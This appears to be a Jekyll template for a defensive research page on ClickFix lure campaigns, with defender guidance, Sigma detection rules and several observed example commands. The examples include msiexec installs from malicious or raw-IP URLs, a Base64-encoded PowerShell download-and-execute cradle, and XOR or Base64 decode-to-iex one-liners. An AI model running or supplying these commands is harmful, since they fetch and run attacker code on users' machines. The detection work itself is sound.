  <div class="cg-chain-stage cg-chain-stage--t1" role="listitem">
    <span class="cg-chain-label">Network fetch</span>
    <span class="cg-chain-sub">IWR / IRM / WebClient / Curl</span>
    <span class="cg-tier-badge cg-tier-t1">T1105 INGRESS TOOL</span>
  </div>
  <div class="cg-chain-stage cg-chain-stage--t2" role="listitem">
    <span class="cg-chain-label">Payload write</span>
    <span class="cg-chain-sub">File-backed delivery routes</span>
    <span class="cg-tier-badge cg-tier-t2">FILE TELEMETRY</span>
  </div>
  <div class="cg-chain-stage cg-chain-stage--t3" role="listitem">
    <span class="cg-chain-label">Cleanup</span>
    <span class="cg-chain-sub">File deletion on some execution paths</span>
    <span class="cg-tier-badge cg-tier-t3">T1070 CLEANUP</span>
  </div>
</div>
<p>A lure visit or clipboard write provides delivery context. Look for a process start on the new-interpreter route and attributed input or runtime activity on the existing-interpreter route. Inline payloads can skip the fetch, and file writes or cleanup depend on what runs later. Fetch and file records can corroborate those steps. To tie evaluation back to a lure, correlate the user session, input and interpreter activity. See the <a href="{{ '/chokepoints/clickfix-techniques/' | relative_url }}">ClickFix Techniques chokepoint page</a> for the scoped routes and telemetry.</p>
  </div>
</details>
    </section>

    <section class="study-chapter" id="defensive-strategy" aria-labelledby="strategy-title">
      <h2 id="strategy-title" data-trend-question="decision">What should a constrained defender do differently?</h2>
      <p class="study-lead" data-research-question="actions">Start with the user session and the runtime that received the input. For a single additional source, prioritize the installer or module-load record that can verify the next operation in the selected case. Confirm any resulting data effect separately.</p>
      <ol class="study-prose" data-research-question="telemetry">
        <li><strong>Investigate the handoff.</strong> Pair browser or proxy context with session-scoped launch or attributed interpreter input. A browser visit can locate exposure, while endpoint events are needed to confirm the handoff.</li>
        <li><strong>Confirm the platform operation.</strong> Use installer, script and file activity for the ROMULUS route. For the ErrTraffic mapping boundary, require the loaded module and process identity. Investigate injection with independent target-process evidence.</li>
        <li><strong>Reduce the opportunity.</strong> Use approved software paths and application controls appropriate to the environment. Test their effect separately from the detector’s behavior.</li>
      </ol>
      {% include trend-investigation.html study="clickfix" part="artifacts" guidance="recommendations" %}
      <h3 id="recommendations">Practitioner detection references</h3>
      <p class="study-caveat">The archived examples describe candidate selectors and correlation. The placement inventory identifies reviewed catalog bindings. Validate behavior and coverage using representative local telemetry.</p>
      <details class="study-disclosure" data-preview-omit="archive">
  <summary>Open technical examples, candidate logic and rule references</summary>
  <div class="study-disclosure-body">
<p>These are candidate selectors tied to specific behaviors. Evaluate broader process and network correlation separately from method-specific patterns. Confirm telemetry fields, environmental baselines and coverage on representative endpoint records.</p>

<div class="det-rec">
  <div class="det-rec-header">
    <span class="det-rec-tier tier-1">T1059</span>
    <div>
      <div class="det-rec-title">Detect unusual parent → PowerShell spawn</div>
      <div class="det-rec-desc">Correlate <code>explorer.exe</code> or <code>cmd.exe</code> (from Run dialog) spawning <code>powershell.exe</code> with a window-hidden flag. The selector can apply across several cradle families when the process ancestry and flags match. See <a href="https://github.com/{{ site.github_username }}/{{ site.github_repo }}/blob/main/sigma-rules/clickfix/hunt.yml" target="_blank" rel="noopener">sigma-rules/clickfix/hunt.yml</a>.</div>
    </div>
  </div>
  {% if site.data.clickgrab_trends.payload_examples.hidden_window.size > 0 %}
  <details>
    <summary>Observed payloads ({{ site.data.clickgrab_trends.payload_examples.hidden_window | size }})</summary>
    {% for ex in site.data.clickgrab_trends.payload_examples.hidden_window %}
    <pre class="cg-payload-example"><code>{{ ex.text }}</code></pre>
    <div class="cg-payload-meta">Observed: {{ ex.date }}</div>
    {% endfor %}
  </details>
  {% endif %}
  <details>
    <summary>Example detection logic</summary>
<pre class="cg-payload-example"><code>title: Browser or Explorer Spawning Hidden PowerShell
logsource:
  category: process_creation
  product: windows
detection:
  selection_interp:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
      - '\cmd.exe'
      - '\wscript.exe'
      - '\mshta.exe'
  selection_parent:
    ParentImage|endswith:
      - '\explorer.exe'
      - '\chrome.exe'
      - '\msedge.exe'
      - '\firefox.exe'
  selection_hidden:
    CommandLine|contains:
      - '-W Hidden'
      - '-WindowStyle Hidden'
      - '-NoProfile'
  condition: selection_interp and selection_parent and selection_hidden
level: high</code></pre>
  </details>
</div>

<div class="det-rec">
  <div class="det-rec-header">
    <span class="det-rec-tier tier-1">T1059</span>
    <div>
      <div class="det-rec-title">Cradle-agnostic network fetch detection</div>
      <div class="det-rec-desc">Move from IWR/IRM string matching to: <em>PowerShell process → outbound HTTP/HTTPS to non-Microsoft, non-CDN domain → path ends in .ps1/.txt/.hta</em>. This catches IWR, Curl, WebClient, and any future cradle. Update Sigma rules to use process+network correlation, not command-string pattern matching.</div>
    </div>
  </div>
  {% assign all_cradle_examples = site.data.clickgrab_trends.payload_examples.iwr_iex | concat: site.data.clickgrab_trends.payload_examples.irm_iex | concat: site.data.clickgrab_trends.payload_examples.webclient | concat: site.data.clickgrab_trends.payload_examples.curl %}
  {% if all_cradle_examples.size > 0 %}
  <details>
    <summary>Observed payloads ({{ all_cradle_examples | size }})</summary>
    {% if site.data.clickgrab_trends.payload_examples.iwr_iex.size > 0 %}
    <div class="cg-payload-label">IWR / IEX</div>
    {% for ex in site.data.clickgrab_trends.payload_examples.iwr_iex %}
    <pre class="cg-payload-example"><code>{{ ex.text }}</code></pre>
    <div class="cg-payload-meta">Observed: {{ ex.date }}</div>
    {% endfor %}
    {% endif %}
    {% if site.data.clickgrab_trends.payload_examples.irm_iex.size > 0 %}
    <div class="cg-payload-label">IRM / IEX</div>
    {% for ex in site.data.clickgrab_trends.payload_examples.irm_iex %}
    <pre class="cg-payload-example"><code>{{ ex.text }}</code></pre>
    <div class="cg-payload-meta">Observed: {{ ex.date }}</div>
    {% endfor %}
    {% endif %}
    {% if site.data.clickgrab_trends.payload_examples.webclient.size > 0 %}
    <div class="cg-payload-label">WebClient</div>
    {% for ex in site.data.clickgrab_trends.payload_examples.webclient %}
    <pre class="cg-payload-example"><code>{{ ex.text }}</code></pre>
    <div class="cg-payload-meta">Observed: {{ ex.date }}</div>
    {% endfor %}
    {% endif %}
    {% if site.data.clickgrab_trends.payload_examples.curl.size > 0 %}
    <div class="cg-payload-label">Curl</div>
    {% for ex in site.data.clickgrab_trends.payload_examples.curl %}
    <pre class="cg-payload-example"><code>{{ ex.text }}</code></pre>
    <div class="cg-payload-meta">Observed: {{ ex.date }}</div>
    {% endfor %}
    {% endif %}
  </details>
  {% endif %}
  <details>
    <summary>Example detection logic</summary>
<pre class="cg-payload-example"><code>title: PowerShell Outbound Fetch of Script Payload
logsource:
  category: network_connection
  product: windows
detection:
  selection_proc:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_outbound:
    Initiated: 'true'
    DestinationPort:
      - 80
      - 443
  filter_internal:
    DestinationIp|cidr:
      - '10.0.0.0/8'
      - '172.16.0.0/12'
      - '192.168.0.0/16'
  filter_ms:
    DestinationHostname|endswith:
      - '.microsoft.com'
      - '.windows.com'
      - '.azure.com'
  condition: selection_proc and selection_outbound and not (filter_internal or filter_ms)
level: high
# Pair with file_event rule matching *.ps1/*.txt/*.hta writes by the same ProcessGuid.</code></pre>
  </details>
</div>

<div class="det-rec">
  <div class="det-rec-header">
    <span class="det-rec-tier tier-2">T1027</span>
    <div>
      <div class="det-rec-title">Detect Base64 decode + execute</div>
      <div class="det-rec-desc"><code>[Convert]::FromBase64String</code> or <code>[Text.Encoding]::UTF8.GetString</code> followed immediately by <code>iex</code> / <code>Invoke-Expression</code>. The encoding act itself is detectable even when the decoded content is not. Base64 jumped from 8.3% of domains in April 2026 to 67% in May 2026 (354/528) before receding in June.</div>
    </div>
  </div>
  {% if site.data.clickgrab_trends.payload_examples.base64.size > 0 %}
  <details>
    <summary>Observed payloads ({{ site.data.clickgrab_trends.payload_examples.base64 | size }})</summary>
    {% for ex in site.data.clickgrab_trends.payload_examples.base64 %}
    <div class="cg-payload-label">Encoded command</div>
    <pre class="cg-payload-example"><code>{{ ex.encoded }}</code></pre>
    <div class="cg-payload-label">Decoded</div>
    <pre class="cg-payload-example"><code>{{ ex.decoded }}</code></pre>
    <div class="cg-payload-meta">Observed: {{ ex.date }}</div>
    {% endfor %}
  </details>
  {% endif %}
  <details>
    <summary>Example detection logic</summary>
<pre class="cg-payload-example"><code>title: PowerShell Base64 Decode Piped to Invoke-Expression
logsource:
  category: process_creation
  product: windows
detection:
  selection_proc:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_decode_exec:
    CommandLine|contains|all:
      - 'FromBase64String'
      - 'iex'
  selection_enc:
    CommandLine|contains:
      - '-EncodedCommand'
      - '-enc '
      - '-e '
  condition: selection_proc and (selection_decode_exec or selection_enc)
level: high</code></pre>
  </details>
</div>

<div class="det-rec">
  <div class="det-rec-header">
    <span class="det-rec-tier tier-2">T1070</span>
    <div>
      <div class="det-rec-title">File write → execute → delete correlation (new Dec 2025)</div>
      <div class="det-rec-desc">Self-delete appeared at scale in December 2025. Correlate: script written to <code>%TEMP%</code> → process execution from that path → file deletion within seconds. After deletion, a disk check can miss the file. Historical file and process telemetry can establish the sequence when available.</div>
    </div>
  </div>
  {% if site.data.clickgrab_trends.payload_examples.self_delete.size > 0 %}
  <details>
    <summary>Observed payloads ({{ site.data.clickgrab_trends.payload_examples.self_delete | size }})</summary>
    {% for ex in site.data.clickgrab_trends.payload_examples.self_delete %}
    <pre class="cg-payload-example"><code>{{ ex.text }}</code></pre>
    <div class="cg-payload-meta">Observed: {{ ex.date }}</div>
    {% endfor %}
  </details>
  {% endif %}
  <details>
    <summary>Example detection logic</summary>
<pre class="cg-payload-example"><code>title: Script Self-Delete After Execution From TEMP
# Correlation: file_event (write) + process_creation + file_event (delete) on same ProcessGuid/TargetFilename within 10s.
logsource:
  product: windows
detection:
  file_write:
    EventID: 11          # Sysmon File Created
    TargetFilename|contains:
      - '\Temp\'
      - '\AppData\Local\Temp\'
    TargetFilename|endswith:
      - '.ps1'
      - '.bat'
      - '.vbs'
      - '.hta'
  process_exec:
    EventID: 1           # Sysmon Process Create
    Image: '%file_write.TargetFilename%'
  file_delete:
    EventID: 23          # Sysmon File Deleted
    TargetFilename: '%file_write.TargetFilename%'
  condition: file_write | followed_by process_exec | followed_by file_delete within 10s
level: high</code></pre>
  </details>
</div>

<div class="det-rec">
  <div class="det-rec-header">
    <span class="det-rec-tier tier-na">INFRA</span>
    <div>
      <div class="det-rec-title">CDN staging: pivot from domain blocking to path-pattern detection</div>
      <div class="det-rec-desc"><code>irp.cdn-website.com</code> is a legitimate CDN. Block it and you break legitimate sites. Instead, alert on PowerShell fetching from <code>*.cdn-website.com</code> paths matching <code>/files/uploaded/*.ps1</code>. Or use JA4/TLS fingerprinting on the outbound connection rather than the destination hostname.</div>
    </div>
  </div>
  {% if site.data.clickgrab_trends.payload_examples.cdn_staging.size > 0 %}
  <details>
    <summary>Observed staging URLs ({{ site.data.clickgrab_trends.payload_examples.cdn_staging | size }})</summary>
    {% for ex in site.data.clickgrab_trends.payload_examples.cdn_staging %}
    <pre class="cg-payload-example"><code>{{ ex.url }}</code></pre>
    <div class="cg-payload-meta">Observed: {{ ex.date }}</div>
    {% endfor %}
  </details>
  {% endif %}
  <details>
    <summary>Example detection logic</summary>
<pre class="cg-payload-example"><code>title: PowerShell Fetching Script From CDN Uploads Path
# Path-based detection: keep the CDN reachable for legitimate use, catch the staging pattern.
logsource:
  category: proxy
detection:
  selection_client:
    c-useragent|contains:
      - 'WindowsPowerShell'
      - 'Microsoft.PowerShell'
  selection_host:
    r-dns|endswith: '.cdn-website.com'
  selection_path:
    cs-uri-path|contains: '/files/uploaded/'
    cs-uri-path|endswith:
      - '.ps1'
      - '.txt'
      - '.hta'
  condition: selection_client and selection_host and selection_path
level: high</code></pre>
  </details>
</div>

<div class="det-rec">
  <div class="det-rec-header">
    <span class="det-rec-tier tier-2">T1218</span>
    <div>
      <div class="det-rec-title">Detect MSIExec fetching packages from non-enterprise URLs</div>
      <div class="det-rec-desc"><code>msiexec.exe</code> with <code>/i http</code> where the URL is not a known enterprise software source, spawned from <code>cmd.exe</code> or <code>explorer.exe</code> (Run dialog). Candidate for the MSIExec route described in the 1,054-domain campaign, which peaked at 87% in November 2025. Validate execution and selector coverage with endpoint telemetry.</div>
    </div>
  </div>
  <details>
    <summary>Observed payloads (3)</summary>
    <pre class="cg-payload-example"><code>msiexec /i hxxps[://]shift-art[.]com/123/cloudflare/verify/humanverfification/cloudflarechallenge/CustomerID37832738/</code></pre>
    <div class="cg-payload-meta">Peak-campaign pattern. Long "verification" path, random CustomerID, cloudflare-themed lure.</div>
    <pre class="cg-payload-example"><code>msiexec /i hxxps[://]verifyhumanbot[.]com/pkg/update.msi /quiet /norestart</code></pre>
    <div class="cg-payload-meta">Silent install with <code>/quiet /norestart</code>. No prompts, no dialogs.</div>
    <pre class="cg-payload-example"><code>msiexec /i hxxp[://]198[.]13[.]158[.]127:5506/i.msi</code></pre>
    <div class="cg-payload-meta">Port-5506 direct-IP staging. Bypasses domain reputation. Raw IP + nonstandard port is the signal.</div>
  </details>
  <details>
    <summary>Example detection logic</summary>
<pre class="cg-payload-example"><code>title: MSIExec Installing Package From Remote URL via Run Dialog
logsource:
  category: process_creation
  product: windows
detection:
  selection_proc:
    Image|endswith: '\msiexec.exe'
  selection_remote:
    CommandLine|contains:
      - '/i http://'
      - '/i https://'
  selection_parent:
    ParentImage|endswith:
      - '\cmd.exe'
      - '\explorer.exe'
      - '\powershell.exe'
  filter_enterprise:
    CommandLine|contains:
      - 'microsoft.com'
      - 'windowsupdate.com'
      - 'office.com'
  condition: selection_proc and selection_remote and selection_parent and not filter_enterprise
level: high</code></pre>
  </details>
</div>

<div class="det-rec">
  <div class="det-rec-header">
    <span class="det-rec-tier tier-1">T1059</span>
    <div>
      <div class="det-rec-title">Detect inline payload decode-and-execute</div>
      <div class="det-rec-desc">PowerShell with <code>-enc</code> flag or XOR decode operations (<code>-bxor</code>, <code>[byte]</code>, <code>[char]</code>) spawned from unusual parent (Run dialog chain). Also: <code>[Convert]::FromBase64String</code> followed by <code>iex</code>. This candidate addresses patterns in the reported 28% to 92% rise in commands with no embedded URL. Evaluate it alongside remote-fetch detection. Each selector covers its own conditions.</div>
    </div>
  </div>
  <details>
    <summary>Observed payloads (3)</summary>
    <pre class="cg-payload-example"><code>powershell -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAiAGgAdAB0AHAAcwA6AC8ALwBiAGEAZAAuAGUAeABhAG0AcABsAGUALwBwAC4AcABzADEAIgApAA==</code></pre>
    <div class="cg-payload-meta">Classic <code>-EncodedCommand</code> dropper. Base64 decodes to an IEX + DownloadString cradle. The encoding is the signal, not the content.</div>
    <pre class="cg-payload-example"><code>powershell -c "$b=[Convert]::FromBase64String('...'); iex ([System.Text.Encoding]::UTF8.GetString($b))"</code></pre>
    <div class="cg-payload-meta"><code>FromBase64String</code> piped to <code>iex</code> inline. No network fetch. Entire payload ships in the clipboard paste.</div>
    <pre class="cg-payload-example"><code>powershell -c "$k=0x13; $e=@(0x42,0x17,0x26,...); -join($e|%{[char]($_ -bxor $k)})|iex"</code></pre>
    <div class="cg-payload-meta">XOR-decode loop. Single-byte key, byte array, <code>-bxor</code> reduction, piped to <code>iex</code>. Pure in-memory decode.</div>
  </details>
  <details>
    <summary>Example detection logic</summary>
<pre class="cg-payload-example"><code>title: PowerShell Inline Decode-and-Execute (No Network Fetch)
logsource:
  category: process_creation
  product: windows
detection:
  selection_proc:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_encoded:
    CommandLine|contains:
      - '-EncodedCommand'
      - '-enc '
      - '-e '
  selection_xor:
    CommandLine|contains|all:
      - '-bxor'
      - '[char]'
  selection_b64_iex:
    CommandLine|contains|all:
      - 'FromBase64String'
      - 'iex'
  selection_parent:
    ParentImage|endswith:
      - '\explorer.exe'
      - '\cmd.exe'
      - '\chrome.exe'
      - '\msedge.exe'
      - '\firefox.exe'
  condition: selection_proc and selection_parent and (selection_encoded or selection_xor or selection_b64_iex)
level: high
# Run alongside the cradle-agnostic network fetch rule. Both are needed.</code></pre>
  </details>
</div>
  </div>
</details>
    </section>

    <section class="study-chapter" id="evidence-sources" aria-labelledby="sources-title">
      <h2 id="sources-title" data-trend-question="measurement">What does the measured evidence establish?</h2>
      <p class="study-lead" data-research-question="unknowns">The archive does not establish executed payloads or affected-user counts. The ROMULUS report leaves theft of specific records unestablished. Archive statistics and candidate rules establish no measured production detector performance.</p>
      <ul class="study-prose">
        <li><a href="https://clickfix.carsonww.com/">ClickFix Hunter</a> supplies the classified per-domain command export used for the charts. August 2025 to July 2026, with partial July collection.</li>
        <li><a href="https://github.com/mhaggis/ClickGrab">ClickGrab</a> supplies crawl volume and staging observations across {{ archive.meta.date_range | escape }}. The archive identifies {{ archive.meta.total_reports }} nightly reports.</li>
        <li><a href="#case-comparison">The source-linked case comparison</a> provides the eSentire publication and incident windows. The ErrTraffic observation window is unavailable in this projection.</li>
      </ul>
      <details class="study-disclosure">
  <summary>Archive totals and export date</summary>
  <div class="study-disclosure-body">
<p>Prepared {{ archive.meta.generated | escape }}. Crawl and classified domain totals refer to different populations.</p>
<div class="cg-stats">
  <div class="cg-stat">
    <div class="cg-stat-val">{{ site.data.clickgrab_trends.meta.total_domains }}</div>
    <div class="cg-stat-lbl">Classified ClickFix domains</div>
  </div>
  <div class="cg-stat">
    <div class="cg-stat-val">{{ site.data.clickgrab_trends.meta.total_sites_crawled | divided_by: 1000 }}k+</div>
    <div class="cg-stat-lbl">Sites crawled (ClickGrab)</div>
  </div>
  <div class="cg-stat">
    <div class="cg-stat-val">{{ site.data.clickgrab_trends.domain_cradles_total.msiexec }}</div>
    <div class="cg-stat-lbl">MSIExec deliveries</div>
  </div>
  <div class="cg-stat">
    <div class="cg-stat-val">{{ site.data.clickgrab_trends.domain_evasion_totals.no_url }}</div>
    <div class="cg-stat-lbl">Commands with no URL</div>
  </div>
  <div class="cg-stat">
    <div class="cg-stat-val">{{ site.data.clickgrab_trends.domain_evasion_totals.base64 }}</div>
    <div class="cg-stat-lbl">Base64 encoded</div>
  </div>
  <div class="cg-stat">
    <div class="cg-stat-val">{{ site.data.clickgrab_trends.domain_evasion_totals.hex_xor }}</div>
    <div class="cg-stat-lbl">Hex-XOR payloads</div>
  </div>
</div>
  </div>
</details>
    </section>
  </article>
</div>

<!-- ── Data injection + chart init ──────────────────────────────────── -->
<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/highlight.js/11.10.0/styles/atom-one-dark.min.css">
<script src="https://cdnjs.cloudflare.com/ajax/libs/highlight.js/11.10.0/highlight.min.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/highlight.js/11.10.0/languages/powershell.min.js"></script>
<script>
window.CLICKGRAB_TRENDS = {domain_monthly: {{ monthly | jsonify }}};
</script>
<script src="{{ '/assets/js/clickgrab-trends.js' | relative_url }}"></script>
<script>
// Collapsible payload example toggles
document.querySelectorAll('.collapsible-header').forEach(function(header) {
  header.addEventListener('click', function() {
    var expanded = header.getAttribute('aria-expanded') === 'true';
    header.setAttribute('aria-expanded', String(!expanded));
    var target = header.getAttribute('data-target');
    var body = target ? document.getElementById(target) : null;
    if (body) body.classList.toggle('collapsed', expanded);
  });
});

// Infra table row expand toggles
document.querySelectorAll('.cg-infra-toggle').forEach(function(btn) {
  btn.addEventListener('click', function() {
    var expanded = btn.getAttribute('aria-expanded') === 'true';
    btn.setAttribute('aria-expanded', String(!expanded));
    var chevron = btn.querySelector('.collapsible-chevron');
    if (chevron) chevron.style.transform = expanded ? '' : 'rotate(90deg)';
    var row = document.getElementById(btn.getAttribute('data-target'));
    if (row) row.classList.toggle('expanded', !expanded);
  });
});

// Syntax highlighting
(function() {
  if (typeof hljs === 'undefined') return;
  function detectLang(text) {
    if (/logsource:|condition:/.test(text)) return 'yaml';
    if (/\$[A-Za-z_]|\bIEX\b|\bInvoke-[A-Z]|\bFromBase64String\b/i.test(text)) return 'powershell';
    return 'bash';
  }
  document.querySelectorAll('pre.cg-payload-example code, pre.logic-block code').forEach(function(el) {
    var text = el.textContent || el.innerText;
    var lang = detectLang(text);
    el.textContent = text; // strip any existing HTML
    el.className = 'language-' + lang;
    hljs.highlightElement(el);
  });
})();
</script>

<script type="module" src="{{ '/assets/js/study-reference-links.mjs' | relative_url }}"></script>
